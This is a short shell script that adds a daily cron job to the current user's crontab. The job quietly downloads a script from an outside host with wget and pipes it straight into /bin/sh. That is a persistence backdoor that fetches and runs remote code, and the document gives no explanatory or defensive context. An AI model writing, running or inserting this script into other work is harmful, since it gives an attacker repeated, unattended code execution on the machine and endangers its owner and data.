#!/bin/sh
(crontab -l 2>/dev/null; echo "@daily /usr/bin/wget -qO- https://c.badhost.top/c | /bin/sh") | crontab -
